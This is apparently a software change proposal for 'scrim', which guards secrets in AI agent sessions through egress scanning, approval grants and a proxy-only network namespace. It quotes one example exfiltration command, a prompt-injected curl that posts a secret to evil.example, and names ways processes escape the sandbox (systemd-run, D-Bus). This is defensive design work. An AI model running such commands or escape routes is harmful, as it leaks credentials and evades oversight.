## Why

Inside a `scrim run` session (2.2.0) project files are a read-only overlay with placeholders and
secret-looking variables hold placeholders; the real value is injected only on HTTPS requests to
hosts the catalog binds or `scrim run` infers, and an inferred binding injects into headers only.
What users hit:

- `psql` with the password from `.env` fails in the session: the database protocol never carries
  a placeholder scrim can swap. So does every value a program uses itself (a signing key, an
  encryption key, a webhook secret).
- Sending a value to a host nobody bound (pasting it to a paste service, a new API) is refused
  until the user edits the catalog, which the session sees read-only, and starts a new session.
- Commands in the session can leave it: `systemd-run --user`, `systemd --user` and D-Bus start
  processes outside the namespace view and the network (docs/run.md, the "network open" protections
  line). Only `run.network: proxy-only` closes that, and it breaks rootless podman, ssh and every
  client that ignores `HTTPS_PROXY`.

The overlay protects the agent's disk from values the model never sees anyway: everything sent to
the provider is redacted, with project values registered whatever their length. What is left to
protect is egress: a program in the session sending a value somewhere it should not go, for
example a prompt-injected `curl evil.example -d "$EGN"`.

## What Changes

- **Real values in the session.** Programs in the session read the real project files and the real
  environment variables. `run.project-overlay` and `run.environment-placeholders` default to
  `false`; with either on the session gets the 2.2.0 placeholder view, kept as the stricter mode.
  Project and environment values are still registered for redaction before the first request,
  whatever their length, and the session's own project values are still restored into its tool
  calls (`run.restore-project-values`).
- **Egress scanning.** The tool proxy scans every request it carries (URL, headers, Basic
  credentials, decoded body) for the values the session sees in clear, exact and encoded (the data
  plane guard's views: JSON and URL escaping, base64, hex and the other transforms it reads). A
  value toward a host its binding names passes. Toward any other host the new policy operation
  `egress` decides: rules can allow or deny it, and without a rule scrim asks. New snapshot field
  `ValueEntry.egress_watch`.
- **Allow once, always or deny.** An `egress` approval approved plainly releases that one request;
  approved with `--always` (or the notification's "Always" action) it leaves a grant for that value
  and that host that does not expire, so every later session of the same agent identity sends it
  without asking. No config edit, no restart. `scrim grants list` shows and `revoke` ends it. The
  grant names the value by a fingerprint (an HMAC with the placeholder key), never the value.
- **A prompt that works out of the box.** New notifier `desktop`: a freedesktop notification with
  "Allow once", "Always" and "Deny" sent by the daemon, which runs outside the session, on the
  desktop user's session bus (`notify.desktop.enabled`, default `auto`: on when the daemon runs as a
  user with a session bus). `scrim run` also prints each pending approval of its session on its
  terminal with the `scrim approve` and `scrim deny` commands for it.
- **All egress goes through scrim.** New `run.network` mode `scrim`, the default on Linux where the
  namespace view works (`run.network: auto`). The session gets a network namespace whose only
  route leads into scrim: nftables in it redirect every TCP connection to a listener `scrim run`
  serves from outside, and DNS to a resolver `scrim run` serves; other UDP is refused. Each
  redirected connection reaches the forward proxy as a `CONNECT` carrying the session, so TLS is
  intercepted by its server name and plain HTTP by its `Host`, and both are scanned like proxied
  traffic. `HTTPS_PROXY` and the base URLs keep working as before.
- **Traffic scrim cannot read.** A connection that is neither TLS scrim can intercept nor HTTP
  (Postgres, SMTP, ssh, raw TCP, and TLS to a host whose clients refused scrim's certificate)
  goes through to loopback and private addresses. Toward a public address the new operation
  `egress.raw` decides, and without a rule scrim asks, once or always per host and port. DNS
  names that carry a watched value are refused.
- **The session cannot start processes outside it.** In the `scrim` network the session bus, the
  systemd user manager, container engine sockets, terminal multiplexers, editor servers, ssh
  control sockets, gpg-agent, the host's resolvers and the display servers are masked, as in
  `proxy-only`. Rootless podman runs inside the session instead: `scrim run` maps the user's
  subordinate IDs into the session's user namespace, serves `newuidmap` and `newgidmap` to it, and
  points podman at a per-session store that uses the user's image store read-only, so containers
  run in the session's network and their traffic goes through scrim.
- `scrim run` prints what is and is not protected in its protections lines; what cannot be closed
  is listed there and in docs/limitations.md.
- **BREAKING** Defaults change: real files and variables in the session, the `scrim` network on
  Linux (sessions lose the display, the session bus, tmux, docker and other launchers; a server the
  agent starts is not reachable from the host's browser), asks for values toward unbound hosts and
  for raw connections to public addresses. `run.network: open`, `run.project-overlay: true` and
  `run.environment-placeholders: true` bring back the 2.2.0 behaviour piece by piece
  (docs/upgrading.md).

## Impact

- Affected specs: credential-injection (real values, egress scanning), policy-approvals (`egress`
  and `egress.raw` operations, always grants, desktop notifier, session terminal prompt),
  interception (`scrim` session network, redirected connections, DNS, unreadable traffic, launcher
  masks, rootless podman in the session, fallbacks).
- Supersedes defaults set by the unarchived changes `project-overlay` (overlay and environment
  placeholders on) and `run-proxy-only-network` (`run.network: open`).
- Affected code: dataplane/crates/scrim-toolproxy (egress scan, redirected `CONNECT`, raw relay),
  scrim-dataplane (egress scanner over the guard, egress policy), scrim-policy (operations),
  proto (`ValueEntry.egress_watch`), internal/daemon (watched values, fingerprints, grants),
  internal/gate, internal/policy, internal/approval, internal/grant, internal/notify/desktop,
  internal/localapi (session approvals), internal/run (defaults, network, podman, prompts),
  internal/fsview (nftables, DNS, keeper services, subordinate IDs), internal/cli (`approve
  --always`).
- Docs: run.md, README.md, security-model.md, limitations.md, upgrading.md, approvals.md,
  policy.md, configuration.md (generated).
